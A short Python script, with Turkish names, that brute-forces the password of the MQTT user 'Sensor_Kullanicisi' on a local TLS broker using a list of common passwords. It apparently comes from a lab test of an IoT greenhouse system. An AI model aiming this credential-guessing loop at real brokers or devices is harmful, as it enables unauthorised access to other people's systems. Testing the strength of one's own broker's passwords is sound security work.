import time
import paho.mqtt.client as mqtt

sifre_listesi = ["123456", "admin", "password", "sera123", "root", "qwerty"]

print("brute-force saldirisi basliyor (hedef: Sensor_Kullanicisi)...")

for sifre in sifre_listesi:
    sonuc = {"kod": None}

    def on_connect(client, userdata, flags, reason_code, properties):
        sonuc["kod"] = str(reason_code)

    client = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2)
    client.on_connect = on_connect
    client.username_pw_set("Sensor_Kullanicisi", sifre)
    client.tls_set(ca_certs="sertifikalar/ca.crt")

    try:
        client.connect("localhost", 8883)
        client.loop_start()
        time.sleep(0.5)
        client.loop_stop()
        client.disconnect()
        print(f"denenen sifre: {sifre:<10} -> sunucu yaniti: {sonuc['kod']}")
    except Exception as e:
        print(f"denenen sifre: {sifre:<10} -> hata: {e}")